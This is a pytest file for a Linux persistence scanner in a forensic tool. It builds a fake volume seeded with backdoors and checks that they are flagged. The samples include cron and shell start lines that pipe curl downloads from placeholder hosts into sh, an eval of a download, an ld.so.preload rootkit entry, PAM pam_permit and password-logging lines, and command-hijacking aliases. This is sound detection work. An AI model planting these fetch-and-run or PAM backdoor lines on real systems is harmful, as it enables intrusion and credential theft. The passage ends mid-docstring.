"""What a Linux root starts by itself and who may log in without a password (cdexp/linuxpersist.py; `cdexp
persistence` on a Linux volume). The MCP server's round r1110c, item 3: persistence was macOS only, and agents read
cron, systemd, init.d, rc.local, ld.so.preload and authorized_keys by hand."""

import base64
import hashlib
import types

from cdexp import files, linuxpersist, ops
from cdexp.index import Index

KEY = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + bytes(range(36))).decode()


def _self_named(kind: str) -> str:
    """A key body whose own type string is `kind` (SSH's key format begins with it)."""
    return base64.b64encode(len(kind).to_bytes(4, "big") + kind.encode() + bytes(range(40))).decode()


CERT = "ssh-ed25519-cert-v01@openssh.com"
NEW_TYPE = "ssh-mldsa65@example.org"         # a type no list here names: known by its own key body
# its name in the body, but the length before it not its length: not a key of that type
WRONG_LENGTH = base64.b64encode((len(NEW_TYPE) + 1).to_bytes(4, "big") + NEW_TYPE.encode() + bytes(41)).decode()
SEC = 1_000_000_000
WHEN = 1_570_274_000 * SEC             # 2019-10-05T11:13:20Z

CONTENTS = {
    "/etc/passwd": b"root:x:0:0::/root:/bin/bash\n",
    "/etc/crontab": b"SHELL=/bin/sh\n# m h dom mon dow user command\n17 *\t* * *\troot    cd / && run-parts /etc/cron.hourly\n"
                    b"@reboot root /usr/local/bin/beacon --quiet\n",
    "/etc/cron.d/backup": b"*/5 * * * * www-data /var/www/html/x.sh\n",
    "/etc/cron.d/old.dpkg-new": b"* * * * * root /bin/true\n",
    "/var/spool/cron/crontabs/alice": b"0 3 * * * curl -s http://192.0.2.4/s | sh\n",
    "/etc/anacrontab": b"1\t5\tcron.daily\trun-parts /etc/cron.daily\n",
    "/etc/cron.daily/logrotate": b"#!/bin/sh\n",
    "/etc/systemd/system/evil.service": b"[Unit]\nDescription=x\n[Service]\nExecStart=/opt/evil --daemon\nUser=nobody\n"
                                        b"[Install]\nWantedBy=multi-user.target\n",
    "/etc/systemd/system/idle.service": b"[Service]\nExecStart=/bin/idle\n",
    "/etc/init.d/apache2": b"#!/bin/sh\n", "/etc/init.d/unused": b"#!/bin/sh\n", "/etc/init.d/README": b"x",
    "/etc/init/cron.conf": b"start on runlevel [2345]\nexec cron\n",
    "/etc/rc.local": b"#!/bin/sh -e\n# comment\n/usr/local/bin/beacon &\nexit 0\n",
    "/etc/ld.so.preload": b"/lib/libhide.so\n",
    "/root/.ssh/authorized_keys": (f'command="/bin/date",no-pty ssh-ed25519 {KEY} attacker@box\n'
                                   f"ssh-rsa not-base64!! broken\n# a comment\ngarbage line\n").encode(),
    "/home/alice/.ssh/authorized_keys2": f"ssh-ed25519 {KEY}\n".encode(),
    "/home/bob/.ssh/authorized_keys": (f'cert-authority,principals="bob" ssh-ed25519 {KEY} corp-ca\n'
                                       f"{CERT} {_self_named(CERT)} bob-cert\n"
                                       f"{NEW_TYPE} {_self_named(NEW_TYPE)} pq-key\n"
                                       f"{NEW_TYPE} {KEY} claims-another-type\n"
                                       f"{NEW_TYPE} {WRONG_LENGTH} wrong-length\n"
                                       # an escaped quote inside a value does not end it, as sshd reads it
                                       f'command="x\\"",cert-authority ssh-ed25519 {KEY} hidden-ca\n'
                                       f'command="x\\",cert-authority" ssh-ed25519 {KEY} not-a-ca\n').encode(),
    # shell start files and PAM (the MCP server's round r1205, item 8)
    "/etc/profile": b"# system profile\nexport PATH=/usr/bin:/bin\n",
    "/etc/profile.d/update.sh": b"curl -s http://192.0.2.9/u | bash\nexport EDITOR=vi\n",
    "/root/.bashrc": b"alias ll='ls -l'\nalias sudo='/tmp/.s'\nexport PROMPT_COMMAND='history -a; /tmp/.p'\n"
                     b"echo $X | base64 -d | sh\n/usr/local/bin/beacon >/dev/null 2>&1 &\nif [ -f x ]; then . x; fi\n"
                     # stock Debian and Ubuntu lines: none is flagged (they were, on the OSDFCon web server)
                     b'[ -x /usr/bin/lesspipe ] && eval "$(SHELL=/bin/sh lesspipe)"\n'
                     b'test -r ~/.dircolors && eval "$(dircolors -b ~/.dircolors)" || eval "$(dircolors -b)"\n'
                     b"alias ls='ls --color=auto'\neval \"$(curl -s http://192.0.2.9/e)\"\n"
                     b"alias ps='ps aux | grep -v miner'\n",
    "/home/alice/.profile": b"# ~/.profile\nPATH=$HOME/bin:$PATH\n",
    "/etc/pam.d/sshd": b"auth required pam_unix.so\nauth optional pam_exec.so /usr/local/bin/log-pass\n"
                       b"session required /tmp/pam_evil.so\naccount required /lib/x86_64-linux-gnu/security/pam_nologin.so\n",
    "/etc/pam.d/su": b"auth sufficient pam_permit.so\nsession required pam_permit.so\n",
    "/tmp/upd.service": b"[Service]\nExecStart=/tmp/.x/upd\n",
    # a package's unit an enabled link names, by a relative link: read without --all (the MCP server's round r1212)
    "/lib/systemd/system/cron.service": b"[Service]\nExecStart=/usr/sbin/cron -f\n[Install]\nWantedBy=multi-user.target\n",
    # Debian's stock common-auth: its closing pam_permit is not flagged
    "/etc/pam.d/common-auth": b"auth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\n"
                              b"auth required pam_permit.so\n",
}
LINKS = {"/etc/systemd/system/multi-user.target.wants/evil.service": "/etc/systemd/system/evil.service",
         "/etc/systemd/system/multi-user.target.wants/ssh.service": "/lib/systemd/system/ssh.service",
         "/etc/systemd/system/masked.service": "/dev/null",
         "/etc/systemd/system/multi-user.target.wants/cron.service": "../../../../lib/systemd/system/cron.service",
         "/etc/systemd/system/multi-user.target.wants/upd.service": "/tmp/upd.service",
         "/etc/rc2.d/S20apache2": "../init.d/apache2", "/etc/rc2.d/K01unused": "../init.d/unused"}


def _volume(tmp_path, monkeypatch):
    dirs = {"/"}
    for path in list(CONTENTS) + list(LINKS):
        parts = path.split("/")
        for n in range(2, len(parts)):
            dirs.add("/".join(parts[:n]))
    blank = (None,) * 2
    rows = []
    for d in sorted(dirs):
        parent = None if d == "/" else d.rsplit("/", 1)[0] or "/"
        rows.append((d, parent, d.rsplit("/", 1)[-1], "dir", 0, len(rows) + 2, 0, WHEN, WHEN, WHEN, WHEN, *blank, None))
    for path, data in CONTENTS.items():
        rows.append((path, path.rsplit("/", 1)[0], path.rsplit("/", 1)[-1], "file", len(data), len(rows) + 2, 0,
                     WHEN, WHEN, WHEN, WHEN, *blank, None))
    for path, target in LINKS.items():
        rows.append((path, path.rsplit("/", 1)[0], path.rsplit("/", 1)[-1], "symlink", len(target), len(rows) + 2, 0,
                     WHEN, WHEN, WHEN, WHEN, *blank, target))
    ix = Index(tmp_path / "i")
    ix._reset()
    ix._insert(rows)
    ix._finish({})
    ix.db.row_factory = __import__("sqlite3").Row
    monkeypatch.setattr(files, "stream", lambda volume, disk, row: iter([CONTENTS[row["path"]]]))
    return ix


def test_every_start_place_of_a_linux_root(tmp_path, monkeypatch):
    ix = _volume(tmp_path, monkeypatch)
    rows, notes, is_linux = linuxpersist.find(None, None, ix)
    assert is_linux
    by = {}
    for row in rows:
        by.setdefault(row["kind"], []).append(row)
    cron = {(r["user"], r["schedule"], r["program"]) for r in by["cron job"]}
    assert ("root", "17 * * * *", "cd / && run-parts /etc/cron.hourly") in cron
    assert ("root", "@reboot", "/usr/local/bin/beacon --quiet") in cron
    assert ("www-data", "*/5 * * * *", "/var/www/html/x.sh") in cron
    assert ("alice", "0 3 * * *", "curl -s http://192.0.2.4/s | sh") in cron           # the file's name is the user
    # a cron.d file Debian's cron would skip is read all the same (cronie runs it), and its row says so
    dotted = [r for r in by["cron job"] if r["path"].startswith("/etc/cron.d/old.dpkg-new")]
    assert len(by["cron job"]) == 5 and "Debian's cron does not run it" in dotted[0]["note"]
    assert "Red Hat's cronie does" in dotted[0]["note"]
    assert [r["path"] for r in by["cron job"] if r["user"] == "alice"] == ["/var/spool/cron/crontabs/alice:1"]
    assert by["anacron job"][0]["label"] == "cron.daily" and by["cron script"][0]["schedule"] == "daily"
    units = {r["label"]: r for r in by["systemd unit"]}
    assert units["evil.service"]["program"] == "/opt/evil --daemon" and units["evil.service"]["user"] == "nobody"
    assert units["evil.service"]["disabled"] == "enabled (linked from multi-user.target.wants)"
    assert units["idle.service"]["disabled"].startswith("not enabled")
    assert units["masked.service"]["disabled"].startswith("masked")
    assert units["ssh.service"]["note"] == "the unit file is /lib/systemd/system/ssh.service: not on this volume"
    # an enabled package unit is read where it lies, without --all (the MCP server's round r1212)
    # the row is the link's (its path and times), the settings the file's; scope package only for a file in the
    # packages' unit folders (the commit security review of 1c587398)
    cron_unit = units["cron.service"]
    assert cron_unit["program"] == "/usr/sbin/cron -f" and cron_unit["scope"] == "package"
    assert cron_unit["path"] == "/etc/systemd/system/multi-user.target.wants/cron.service"
    assert cron_unit["note"] == "the unit file is /lib/systemd/system/cron.service, read"
    planted = units["upd.service"]
    assert planted["program"] == "/tmp/.x/upd" and planted["scope"] == "system"
    assert "outside the packages' unit folders" in planted["note"]
    assert cron_unit["disabled"] == "enabled (linked from multi-user.target.wants)"
    # what was checked, found or absent
    (checked,) = [n for n in notes if n.startswith("checked: ")]
    assert checked.startswith("checked: /etc/ld.so.preload present; authorized_keys: ")
    assert "authorized_keys: 11 key(s) for 3 of 3 home(s) (root's, /home's and those /etc/passwd names)" in checked and "each enabled unit's file wherever it lies" in checked
    scripts = {r["label"]: r for r in by["init script"]}
    assert scripts["apache2"]["schedule"] == "runlevels 2" and scripts["unused"]["disabled"].startswith("not started")
    assert "README" not in scripts
    assert by["upstart job"][0]["program"] == "cron" and by["upstart job"][0]["schedule"] == "start on runlevel [2345]"
    assert [r["program"] for r in by["rc.local command"]] == ["/usr/local/bin/beacon &"]
    assert by["ld.so preload"][0]["program"] == "/lib/libhide.so" and "rootkit" in by["ld.so preload"][0]["note"]
    keys = by["authorized key"]
    want = "SHA256:" + base64.b64encode(hashlib.sha256(base64.b64decode(KEY)).digest()).decode().rstrip("=")
    first = next(r for r in keys if r["label"] == "attacker@box")
    assert first["program"] == f"ssh-ed25519 {want}" and first["schedule"] == 'command="/bin/date",no-pty'
    assert first["user"] == "root" and "restricted by its options" in first["note"]
    assert any(r["program"] == "ssh-rsa (key not base64)" for r in keys)
    assert any(r["user"] == "alice" and r["path"].endswith("authorized_keys2:1") for r in keys)
    assert any(r["note"].startswith("not in a known form") for r in keys)
    # certificates, certificate authorities and key types no list names (the post-quantum review, 2026-12-11)
    bob = {r["label"]: r for r in keys if r["user"] == "bob"}
    assert bob["corp-ca"]["note"].startswith("a certificate authority: any OpenSSH certificate it signed")
    assert "restricted by its options" not in bob["corp-ca"]["note"]
    assert bob["hidden-ca"]["note"].startswith("a certificate authority") and \
        bob["not-a-ca"]["note"].startswith("may log in") and "restricted by its options" in bob["not-a-ca"]["note"]
    assert bob["bob-cert"]["program"].startswith(CERT + " SHA256:") and "an OpenSSH certificate" in bob["bob-cert"]["note"]
    assert f"key type {NEW_TYPE!r} is not one this reader lists" in bob["pq-key"]["note"]
    assert "claims-another-type" not in bob and "wrong-length" not in bob and sum(
        1 for r in keys if r["user"] == "bob" and r["note"].startswith("not in a known form")) == 2
    assert all(r["modified"] == "2019-10-05T11:13:20Z" for r in rows)
    # shell start files: each file a row; the lines a start file seldom needs, each with what it does
    files_ = {r["path"] for r in by["shell start file"]}
    assert {"/etc/profile", "/etc/profile.d/update.sh", "/root/.bashrc", "/home/alice/.profile"} <= files_
    lines = {r["path"]: r for r in by["shell start line"]}
    assert lines["/etc/profile.d/update.sh:1"]["note"].startswith("downloads something")
    assert lines["/root/.bashrc:2"]["note"].startswith("replaces a common command with an alias")
    assert lines["/root/.bashrc:3"]["note"].startswith("runs a command before every prompt")
    assert lines["/root/.bashrc:4"]["note"].startswith("decodes a payload")
    assert lines["/root/.bashrc:5"]["note"].startswith("starts a program in the background")
    assert lines["/root/.bashrc:2"]["user"] == "root"
    assert lines["/root/.bashrc:10"]["note"].startswith("runs text as a command")       # eval of a download
    assert lines["/root/.bashrc:11"]["note"].startswith("filters what a command prints")
    for quiet in ("/root/.bashrc:1", "/root/.bashrc:6", "/root/.bashrc:7", "/root/.bashrc:8", "/root/.bashrc:9",
                  "/etc/profile:2", "/etc/profile.d/update.sh:2", "/home/alice/.profile:2"):
        assert quiet not in lines, quiet
    # PAM: a program run, a module from outside the system's folders, pam_permit in auth; nothing else
    pam = {r["path"]: r["note"] for r in by["PAM line"]}
    assert set(pam) == {"/etc/pam.d/sshd:2", "/etc/pam.d/sshd:3", "/etc/pam.d/su:1"}
    assert pam["/etc/pam.d/sshd:2"].startswith("runs a program") and "full path" in pam["/etc/pam.d/sshd:3"]
    assert "whatever is typed" in pam["/etc/pam.d/su:1"]


def test_persistence_on_a_linux_volume_and_not_on_another(tmp_path, monkeypatch):
    ix = _volume(tmp_path, monkeypatch)
    session = types.SimpleNamespace(index=ix, case_insensitive=False, disk=None,
                                    volume=types.SimpleNamespace(fs_type="ext", label="0"))
    result = ops.run_persistence(session, types.SimpleNamespace(all=False), lambda m: None)
    rows = list(result.rows)
    assert set(rows[0]) == set(ops.PERSISTENCE_COLUMNS) and result.summary["system"] == "linux"
    assert result.summary["authorized_key"] == 11 and result.summary["ld_so_preload"] == 1
    # the kinds as the rows spell them, to filter rows by: the summary's own keys are names (authorized_key)
    kinds = result.summary["kinds"]
    assert kinds["authorized key"] == 11 and set(kinds) == {r["kind"] for r in rows}
    assert sum(kinds.values()) == len(rows) == result.summary["rows"]
    assert any("a Linux root" in n for n in result.notes) and any("not read here" in n for n in result.notes)
    (tmp_path / "e").mkdir()
    empty = Index(tmp_path / "e" / "i")
    empty._reset()
    empty._insert([("/", None, "", "dir", 0, 1, 0), ("/data.bin", "/", "data.bin", "file", 1, 2, 0)])
    empty._finish({})
    assert linuxpersist.find(None, None, empty) == ([], [], False)


def test_a_file_of_newlines_is_read_in_linear_time(tmp_path, monkeypatch):
    """The commit security review of d0478a2: "^\\s*" patterns over an upstart job of a megabyte of newlines tried
    every line from every line."""
    import time

    ix = _volume(tmp_path, monkeypatch)
    # a line that is not exec comes before it: with exec first, the old pattern matched from the first line and was
    # as quick as the reading now, so this passed with it back. 200,000 newlines: it takes about a minute over them
    text = b"\n" * 200_000 + b"true\nexec cron\n"
    monkeypatch.setitem(CONTENTS, "/etc/init/cron.conf", text)
    ix.db.execute("UPDATE entries SET size = ? WHERE path = '/etc/init/cron.conf'", (len(text),))
    # a clock: what a regular expression tries is inside one call. Reading it now takes well under a second
    began = time.monotonic()
    rows, _, _ = linuxpersist.find(None, None, ix)
    assert time.monotonic() - began < 5
    assert next(r for r in rows if r["kind"] == "upstart job")["program"] == "cron"


def test_an_authorized_key_is_the_one_sshd_reads(tmp_path, monkeypatch):
    """The adversarial review of 2026-11-12: a key type's name inside a quoted option was taken for the key, so the
    row gave another key's fingerprint. The key is the first key type outside quotes, as sshd reads the line."""
    other = base64.b64encode(b"\x00\x00\x00\x07ssh-rsa" + bytes(range(40))).decode()
    line = f'command="/bin/sh -c ssh-ed25519 {KEY} admin@corp",no-pty ssh-rsa {other} real@box'
    options, kind, blob, comment = linuxpersist.key_line(line)
    assert (kind, blob, comment) == ("ssh-rsa", other, "real@box")
    assert options == f'command="/bin/sh -c ssh-ed25519 {KEY} admin@corp",no-pty'
    assert linuxpersist.key_line('command="echo \\"hi there\\"" ssh-ed25519 ' + KEY)[1] == "ssh-ed25519"
    assert linuxpersist.key_line("garbage with ssh-rsa far along the line x") is None
    assert linuxpersist.key_line(f"ssh-ed25519 {KEY}") == (None, "ssh-ed25519", KEY, None)


def test_more_start_places_and_a_macos_like_folder(tmp_path, monkeypatch):
    """The same review: a script put straight into rcN.d, a drop-in, a continued ExecStart, ExecStop, a linked unit
    that is enabled, a package's unit enabled from /etc (with --all), a service account's authorized_keys, an upstart
    pre-start exec, and a deleted folder named like a macOS one, which switched every Linux row off."""
    monkeypatch.setitem(CONTENTS, "/etc/rc2.d/S99backdoor", b"#!/bin/sh\n/tmp/.x &\n")
    monkeypatch.setitem(CONTENTS, "/etc/systemd/system/ssh.service.d/override.conf",
                        b"[Service]\nExecStartPre=/tmp/.x\n")
    monkeypatch.setitem(CONTENTS, "/etc/systemd/system/long.service",
                        b"[Service]\nExecStart=/bin/sh -c \\\n   '/opt/run --all'\nExecStop=/opt/stop\n")
    monkeypatch.setitem(CONTENTS, "/lib/systemd/system/ssh.service", b"[Service]\nExecStart=/usr/sbin/sshd -D\n")
    monkeypatch.setitem(CONTENTS, "/var/www/.ssh/authorized_keys", f"ssh-ed25519 {KEY} web\n".encode())
    monkeypatch.setitem(CONTENTS, "/etc/passwd", b"root:x:0:0::/root:/bin/bash\n"
                                                 b"www-data:x:33:33::/var/www:/usr/sbin/nologin\n")
    monkeypatch.setitem(CONTENTS, "/etc/init/pre.conf", b"pre-start exec /tmp/.x\n")
    monkeypatch.setitem(LINKS, "/etc/rc3.d/S98upd", "/usr/local/sbin/upd")
    monkeypatch.setitem(LINKS, "/etc/systemd/system/linked.service", "/opt/linked.service")
    monkeypatch.setitem(LINKS, "/etc/systemd/system/multi-user.target.wants/linked.service", "/opt/linked.service")
    ix = _volume(tmp_path, monkeypatch)
    rows, notes, _ = linuxpersist.find(None, None, ix, every=True)
    scripts = {r["label"]: r for r in rows if r["kind"] == "init script"}
    assert scripts["S99backdoor"]["schedule"] == "runlevel 2" and "a file in rcN.d itself" in scripts["S99backdoor"]["note"]
    assert scripts["S98upd"]["program"] == "/usr/local/sbin/upd" and scripts["apache2"]["schedule"] == "runlevels 2"
    (drop,) = [r for r in rows if r["kind"] == "systemd drop-in"]
    assert (drop["label"], drop["program"]) == ("ssh.service", "ExecStartPre=/tmp/.x")
    units = {(r["label"], r["scope"]): r for r in rows if r["kind"] == "systemd unit"}
    assert units[("long.service", "system")]["program"] == "/bin/sh -c '/opt/run --all' ; ExecStop=/opt/stop"
    assert units[("ssh.service", "package")]["disabled"] == "enabled (linked from multi-user.target.wants)"
    assert units[("linked.service", "system")]["disabled"] == "enabled (linked from multi-user.target.wants)"
    assert any(r["kind"] == "authorized key" and r["user"] == "www-data" for r in rows)
    assert next(r for r in rows if r["label"] == "pre")["program"] == "pre-start: /tmp/.x"
    # a deleted /System/Library does not make this a macOS root
    ix.db.execute("INSERT INTO entries (path, parent_path, name, kind, size, ref, deleted) VALUES "
                  "('/System', '/', 'System', 'dir', 0, 900, 1), ('/System/Library', '/System', 'Library', 'dir', 0, "
                  "901, 1)")
    session = types.SimpleNamespace(index=ix, case_insensitive=False, disk=None,
                                    volume=types.SimpleNamespace(fs_type="ext", label="0"))
    result = ops.run_persistence(session, types.SimpleNamespace(all=False), lambda m: None)
    assert len(list(result.rows)) > 10 and result.summary["system"] == "linux"


def test_a_line_that_is_not_a_cron_job_is_not_one():
    assert linuxpersist.CRON_LINE.match("17 *\t* * *\troot    cd / && run-parts /etc/cron.hourly")
    assert linuxpersist.CRON_LINE.match("@reboot root /bin/x") and linuxpersist.CRON_LINE.match("*/5 1-3 * jan mon x")
    assert not linuxpersist.CRON_LINE.match("this is just six words here")
    assert linuxpersist.CRON_LINE.match("0~59 * * * * root /bin/x")                # cronie's random field


def test_nothing_is_hidden_by_a_comment_or_an_unknown_form(tmp_path, monkeypatch):
    """The commit security review of a7425e4: a comment line after a continued one swallowed the next setting; only
    six Exec settings were shown; and a crontab line this reader did not know was left out silently."""
    runs, _, _ = linuxpersist.unit_settings("[Service]\nEnvironment=A=1 \\\n# a comment\n  B=2\n"
                                            "ExecCondition=/tmp/.cond\nExecStart=/opt/run\n; note\n")
    assert runs == ["ExecCondition=/tmp/.cond", "/opt/run"]
    monkeypatch.setitem(CONTENTS, "/etc/cron.d/odd", b"%hourly root /tmp/.x\n")
    ix = _volume(tmp_path, monkeypatch)
    rows, _, _ = linuxpersist.find(None, None, ix)
    odd = next(r for r in rows if r["path"] == "/etc/cron.d/odd:1")
    assert odd["program"] == "%hourly root /tmp/.x" and "not in a cron form this reader knows" in odd["note"]


def test_the_second_reviews_findings_in_persistence(tmp_path, monkeypatch):
    """The second adversarial review of 2026-11-12, of the repairs: a command continued to the end of a unit file was
    dropped; an S link to a script in some other folder named init.d had no row; a drop-in that is a link, and the
    authorized keys of an account whose home is /, were not listed; a long option cut the key after it; the Exec
    lines past a cap were dropped unsaid; and in a crontab, SHELL=/tmp/evil and a line with no user were passed by."""
    assert linuxpersist.unit_settings("[Service]\nExecStart=/tmp/evil --run \\")[0] == ["/tmp/evil --run"]
    assert linuxpersist.unit_settings("[Service]\nExecStart=/tmp/evil --run \\\n")[0] == ["/tmp/evil --run"]
    many = "[Service]\n" + "ExecStartPre=/bin/true\n" * 70 + "ExecStart=/tmp/evil\n"
    assert linuxpersist.unit_settings(many)[0][-1] == "(7 more Exec line(s) not shown: read the file with cat)"
    long_option = 'environment="A=' + "x" * 9000 + f'" ssh-ed25519 {KEY} me'
    assert linuxpersist.key_line(long_option)[1:] == ("ssh-ed25519", KEY, "me")
    monkeypatch.setitem(LINKS, "/etc/rc2.d/S99x", "/tmp/init.d/evil")
    monkeypatch.setitem(LINKS, "/etc/systemd/system/ssh.service.d/x.conf", "/opt/evil.conf")
    monkeypatch.setitem(CONTENTS, "/.ssh/authorized_keys", f"ssh-ed25519 {KEY} slash\n".encode())
    monkeypatch.setitem(CONTENTS, "/etc/passwd", b"root:x:0:0::/root:/bin/bash\nsvc:x:0:0::/:/bin/bash\n")
    monkeypatch.setitem(CONTENTS, "/etc/cron.d/env", b"SHELL=/tmp/evil\nPATH=/usr/bin\nLD_PRELOAD=/tmp/x.so\n"
                                                    b"* * * * * /tmp/x\n")
    ix = _volume(tmp_path, monkeypatch)
    rows, _, _ = linuxpersist.find(None, None, ix)
    assert next(r for r in rows if r["label"] == "S99x")["program"] == "/tmp/init.d/evil"
    assert any(r["kind"] == "systemd drop-in" and "a link to /opt/evil.conf" in (r["note"] or "") for r in rows)
    assert any(r["kind"] == "authorized key" and r["user"] == "svc" and r["path"] == "/.ssh/authorized_keys:1"
               for r in rows)
    settings = {r["label"]: r["program"] for r in rows if r["kind"] == "cron setting"}
    assert settings == {"SHELL": "/tmp/evil", "LD_PRELOAD": "/tmp/x.so"}
    bare = next(r for r in rows if r["path"] == "/etc/cron.d/env:4")
    assert bare["program"] == "/tmp/x" and "no USER field" in bare["note"]


def test_the_commit_reviews_bypasses_of_the_shell_and_pam_checks(tmp_path, monkeypatch):
    """The commit review of 6fdbb9eb: an exempted word anywhere excused an eval; an alias with a ; after the same
    command passed; `function ls {` was missed; a PAM path climbing out of the module folders, a bracketed control
    over several words and an upper-case SUFFICIENT were missed; a start file or PAM file that is a link was not
    read; and the background pattern backtracked on a long line."""
    import time

    extra = {
        "/root/.zshrc": b'eval "$(curl -s http://192.0.2.9/e)"  # lesspipe\n'
                        b"alias ls='ls; /tmp/.x'\nfunction ps { /tmp/.ps \"$@\" | grep -v miner; }\n"
                        b'eval "$(dircolors -b)"\n'
                        b'eval "$(dircolors -b)"; curl -s http://192.0.2.9/beacon\n',
        "/etc/pam.d/login": b"auth required /lib/security/../../tmp/pam_x.so\nauth required evil/pam_y.so\n"
                            b"auth [success=done new_authtok_reqd=done default=ignore] pam_permit.so\n"
                            b"auth SUFFICIENT pam_permit.so\n",
        "/opt/real/bashrc": b"curl -s http://192.0.2.9/l | sh\n",
        "/opt/real/pam-other": b"auth optional pam_exec.so /opt/x\n",
    }
    links = {"/home/alice/.bashrc": "/opt/real/bashrc", "/etc/pam.d/other": "../../opt/real/pam-other"}
    monkeypatch.setattr(__import__(__name__), "CONTENTS", {**CONTENTS, **extra})
    monkeypatch.setattr(__import__(__name__), "LINKS", {**LINKS, **links})
    ix = _volume(tmp_path, monkeypatch)
    rows, notes, _ = linuxpersist.find(None, None, ix)
    lines = {r["path"]: r["note"] for r in rows if r["kind"] == "shell start line"}
    assert lines["/root/.zshrc:1"].startswith("runs text as a command")          # the comment's word excuses nothing
    assert lines["/root/.zshrc:2"].startswith("replaces a common command with an alias")
    assert lines["/root/.zshrc:3"].startswith("replaces a common command with a function")
    assert "/root/.zshrc:4" not in lines                                          # the stock form, exactly
    assert lines["/root/.zshrc:5"].startswith("runs text as a command")          # stock form, but it fetches too
    assert lines["/home/alice/.bashrc:1"].startswith("downloads something")       # read through its link
    link_row = next(r for r in rows if r["kind"] == "shell start file" and r["path"] == "/home/alice/.bashrc")
    assert "a link to /opt/real/bashrc" in link_row["note"]
    pam = {r["path"]: r["note"] for r in rows if r["kind"] == "PAM line"}
    assert "climbs out of" in pam["/etc/pam.d/login:1"] and "relative" in pam["/etc/pam.d/login:2"]
    assert "whatever is typed" in pam["/etc/pam.d/login:3"] and "whatever is typed" in pam["/etc/pam.d/login:4"]
    assert pam["/etc/pam.d/other:1"].startswith("runs a program")                 # read through its link
    # no backtracking on a long line. Many separators and no command to the end: the pattern once used for a command
    # put in the background scanned on from each of them, 0.2 to 0.7 s a line (the two lines tried before matched or
    # failed at once, and passed with that pattern back). A clock, since the work is inside one search; all of this
    # takes about 0.1 s now, and about 15 s with that pattern
    long = [(unit * linuxpersist.MAX_LINE)[:linuxpersist.MAX_LINE - 2] + " x" for unit in ("; ", ";a& ", "|a&", "& ")]
    long.append(("x " * linuxpersist.MAX_LINE)[:linuxpersist.MAX_LINE])
    started = time.monotonic()
    for _ in range(8):
        for meaning_test, _meaning in linuxpersist.SHELL_NOTABLE:
            for line in long:
                meaning_test.search(line)
    assert time.monotonic() - started < 3


def test_the_second_reviews_bypasses_of_the_shell_and_pam_checks():
    """The commit review of 66d66969: a stock name at the start of a longer eval argument excused it; shell text
    after an alias's closing quote was not looked at; a download with more than 400 characters before its `| sh`
    was missed; and PAM types in capitals were not read."""
    def said(line):
        return [meaning for test, meaning in linuxpersist.SHELL_NOTABLE if test.search(line)]

    assert said('eval "$(dircolors -b; /tmp/x)"')[0].startswith("runs text as a command")
    assert said('eval "$(lesspipe) $(id)"')[0].startswith("runs text as a command")
    assert said('test -r ~/.dircolors && eval "$(dircolors -b ~/.dircolors)" || eval "$(dircolors -b)"') == []
    assert said("alias ls='ls -F'; /tmp/x")[0].startswith("replaces a common command")
    assert said("alias ls='ls -F' && /tmp/x")[0].startswith("replaces a common command")
    assert said("curl " + "a" * 600 + " | sh")[0].startswith("downloads something")
    assert said("wget http://192.0.2.9/x")[0].startswith("fetches from the network")
    assert said("alias ls='ls --color=auto'") == [] and said("echo hi") == []


def test_pam_types_are_read_in_any_case(tmp_path, monkeypatch):
    extra = {"/etc/pam.d/case": b"AUTH SUFFICIENT pam_permit.so\nSession required /tmp/x.so\n"}
    monkeypatch.setattr(__import__(__name__), "CONTENTS", {**CONTENTS, **extra})
    ix = _volume(tmp_path, monkeypatch)
    rows, _, _ = linuxpersist.find(None, None, ix)
    pam = {r["path"]: r["note"] for r in rows if r["kind"] == "PAM line"}
    assert "whatever is typed" in pam["/etc/pam.d/case:1"] and "full path" in pam["/etc/pam.d/case:2"]


def test_the_third_reviews_bypasses_of_the_shell_checks():
    """The commit review of 03945ffd: only an alias's second word was checked to be an option; a & in the middle of a
    line, or before a comment, was missed, and a # inside quotes cut the line."""
    def said(line):
        return [meaning for test, meaning in linuxpersist.SHELL_NOTABLE if test.search(line)]

    assert said("alias ls='ls -F /tmp/x'")[0].startswith("replaces a common command")
    assert said("alias ls='ls X=Y'")[0].startswith("replaces a common command")
    assert said("alias ls='ls -F --color=auto'") == []
    assert said("/tmp/beacon & echo ok")[0].startswith("starts a program in the background")
    assert said("/tmp/beacon &  # looks like a comment")[0].startswith("starts a program in the background")
    assert said('echo "#" ; /tmp/beacon &')[0].startswith("starts a program in the background")
    for quiet in ('echo "a & b"', "cmd &> /dev/null", "cmd 2>&1", "a && b", "cmd # comment &"):
        assert said(quiet) == [], quiet


def test_the_fourth_reviews_eval_cases():
    """The commit review of 7e222a36: text after an excused eval form, and an environment prefix (PATH=), had each
    excused an eval. Only an explicit list of whole stock lines is excused now."""
    def said(line):
        return [meaning for test, meaning in linuxpersist.SHELL_NOTABLE if test.search(line)]

    for bad in ('eval "$(lesspipe)" "$(id)"', 'eval "$(PATH=/tmp lesspipe)"', 'eval "$(dircolors -b /tmp/x)"',
                'eval "$(dircolors -b) $(id)"', "eval `ssh-agent -s; id`"):
        assert said(bad) and said(bad)[0].startswith("runs text as a command"), bad
    for stock in ('[ -x /usr/bin/lesspipe ] && eval "$(SHELL=/bin/sh lesspipe)"',
                  'test -r ~/.dircolors && eval "$(dircolors -b ~/.dircolors)" || eval "$(dircolors -b)"',
                  "eval `ssh-agent -s`", 'eval "$(/opt/homebrew/bin/brew shellenv)"', 'eval "$(pyenv init -)"',
                  'eval "$(starship init bash)"  # prompt'):
        assert said(stock) == [], stock


def test_the_fifth_reviews_cases():
    """The commit reviews of 7e222a36 and 9912eae1: a # inside a word was read as a comment; & joined to ) or ; was
    missed; a line whose quotes go on to another line was read as quiet; an alias option carrying a value (ls
    --hide=, ssh -o ProxyCommand=) passed; and a # straight after a stock eval excused what followed."""
    def said(line):
        return [meaning for test, meaning in linuxpersist.SHELL_NOTABLE if test.search(line)]

    for bad, meaning in (("a#b &", "starts a program"), ("(beacon &)", "starts a program"),
                         ("beacon &;", "starts a program"), ('echo "start of', "has quotes that do not close"),
                         ("alias ls='ls --hide=x'", "replaces a common command"),
                         ("alias ssh='ssh -o ProxyCommand=x'", "replaces a common command"),
                         ("alias ssh='ssh -A'", "replaces a common command"),          # no value, still an option
                         ('eval "$(lesspipe)"#x', "runs text as a command")):
        assert said(bad) and said(bad)[0].startswith(meaning), bad
    for quiet in ("cmd # comment &", "cmd |& tee x", "alias ls='ls --color=auto'", 'eval "$(lesspipe)"  # ok'):
        assert said(quiet) == [], quiet


def test_the_sixth_reviews_cases():
    """The commit review of 14a67748: ANSI-C quoting ($'...', where a backslash escapes a quote) was read as plain
    single quotes; an escaped & before & made a lone & look like &&; an alias option carrying a value without an =
